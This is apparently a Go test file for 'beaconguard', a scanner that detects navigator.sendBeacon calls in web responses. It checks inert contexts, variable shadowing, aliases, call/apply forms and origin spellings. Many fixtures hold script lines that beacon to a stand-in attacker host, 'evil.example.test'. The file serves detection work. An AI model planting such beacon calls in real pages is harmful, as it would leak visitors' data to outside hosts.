package beaconguard

import (
	"strings"
	"testing"
	"time"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

func wave55Page(id, url, body string) models.Exchange {
	return models.Exchange{IdentityLabel: id, Method: "GET", URL: url,
		Status: 200, ResponseBody: body}
}

func TestWave55InertContextsQuiet(t *testing.T) {
	for _, body := range []string{
		`<textarea>navigator.sendBeacon("http://evil.example.test/x")</textarea>`,
		`<template><script>navigator.sendBeacon("http://evil.example.test/x")</script></template>`,
		`<p>Call navigator.sendBeacon("http://evil.example.test/x") to report.</p>`,
		`<script src="/a.js">navigator.sendBeacon("http://evil.example.test/x")</script>`,
		`<script type="application/json">{"x":1}</script>`,
		`<div onbanana="navigator.sendBeacon('http://evil.example.test/x')"></div>`,
	} {
		entries := Analyze([]models.Exchange{
			wave55Page("alice", "https://app.example.test/a", body),
		})
		if len(entries) != 0 {
			t.Fatalf("inert context flagged: %s -> %+v", body, entries)
		}
	}
	// Handler attributes and live scripts still count.
	for _, body := range []string{
		`<body onload="navigator.sendBeacon('http://evil.example.test/x')">`,
		`<script>navigator.sendBeacon("http://evil.example.test/x")</script>`,
	} {
		entries := Analyze([]models.Exchange{
			wave55Page("alice", "https://app.example.test/a", body),
		})
		if len(entries) != 1 || entries[0].Verdict != VerdictHTTPDowngrade {
			t.Fatalf("live beacon missed: %s -> %+v", body, entries)
		}
	}
}

func TestWave55ShadowAndQualifier(t *testing.T) {
	for _, body := range []string{
		`<script>const navigator={sendBeacon(u){}};navigator.sendBeacon("http://evil.example.test/x")</script>`,
		`<script>foo.navigator.sendBeacon("http://evil.example.test/x")</script>`,
		`<script>function f(navigator){navigator.sendBeacon("http://evil.example.test/x")}</script>`,
	} {
		entries := Analyze([]models.Exchange{
			wave55Page("alice", "https://app.example.test/a", body),
		})
		if len(entries) != 0 {
			t.Fatalf("shadowed/foreign navigator flagged: %s -> %+v", body, entries)
		}
	}
	entries := Analyze([]models.Exchange{
		wave55Page("alice", "https://app.example.test/a",
			`<script>const navigator={};window.navigator.sendBeacon("http://evil.example.test/x")</script>`),
	})
	if len(entries) != 1 || entries[0].Verdict != VerdictHTTPDowngrade {
		t.Fatalf("qualified navigator missed under shadow: %+v", entries)
	}
}

func TestWave55AliasesAndCallApply(t *testing.T) {
	for _, body := range []string{
		`<script>const n=navigator;n.sendBeacon("http://evil.example.test/x")</script>`,
		`<script>const sb=navigator.sendBeacon;sb("http://evil.example.test/x")</script>`,
		`<script>const {sendBeacon}=navigator;sendBeacon("http://evil.example.test/x")</script>`,
		`<script>const {sendBeacon: sb}=window.navigator;sb("http://evil.example.test/x")</script>`,
		`<script>navigator.sendBeacon.call(navigator,"http://evil.example.test/x")</script>`,
		`<script>navigator.sendBeacon.apply(navigator,["http://evil.example.test/x"])</script>`,
	} {
		entries := Analyze([]models.Exchange{
			wave55Page("alice", "https://app.example.test/a", body),
		})
		if len(entries) != 1 || entries[0].Verdict != VerdictHTTPDowngrade {
			t.Fatalf("alias/call beacon missed: %s -> %+v", body, entries)
		}
	}
	// Use before definition and after reassignment stay quiet.
	for _, body := range []string{
		`<script>n.sendBeacon("http://evil.example.test/x");const n=navigator;</script>`,
		`<script>let n=navigator;n={sendBeacon(u){}};n.sendBeacon("http://evil.example.test/x")</script>`,
	} {
		entries := Analyze([]models.Exchange{
			wave55Page("alice", "https://app.example.test/a", body),
		})
		if len(entries) != 0 {
			t.Fatalf("dead alias flagged: %s -> %+v", body, entries)
		}
	}
}

func TestWave55OriginSpellings(t *testing.T) {
	cases := []struct{ page, target string }{
		{"https://app.example.test/a", "https://app.example.test./x"},
		{"https://localhost/a", "https://127.0.0.1/x"},
		{"https://app.example.test/a", "https://%61pp.example.test/x"},
		{"https://127.0.0.1/a", "https://foo.localhost/x"},
	}
	for _, tc := range cases {
		entries := Analyze([]models.Exchange{
			wave55Page(" alice ", tc.page,
				`<script>navigator.sendBeacon("`+tc.target+`")</script>`),
		})
		if len(entries) != 1 || entries[0].Verdict != VerdictSameOrigin ||
			len(entries[0].Identities) != 1 || entries[0].Identities[0] != "alice" {
			t.Fatalf("origin spelling %s -> %s: %+v", tc.page, tc.target, entries)
		}
	}
}

func TestWave55StressBounds(t *testing.T) {
	body := strings.Repeat("<!--x-->", 30000)
	start := time.Now()
	Analyze([]models.Exchange{wave55Page("alice", "https://app.example.test/a", body)})
	if elapsed := time.Since(start); elapsed > 2*time.Second {
		t.Fatalf("many comments took %v", elapsed)
	}
	nested := "<script>const s=" + strings.Repeat("`a${", 5000) + "1" +
		strings.Repeat("}`", 5000) + ";</script>"
	start = time.Now()
	Analyze([]models.Exchange{wave55Page("alice", "https://app.example.test/a", nested)})
	if elapsed := time.Since(start); elapsed > 2*time.Second {
		t.Fatalf("nested templates took %v", elapsed)
	}
}
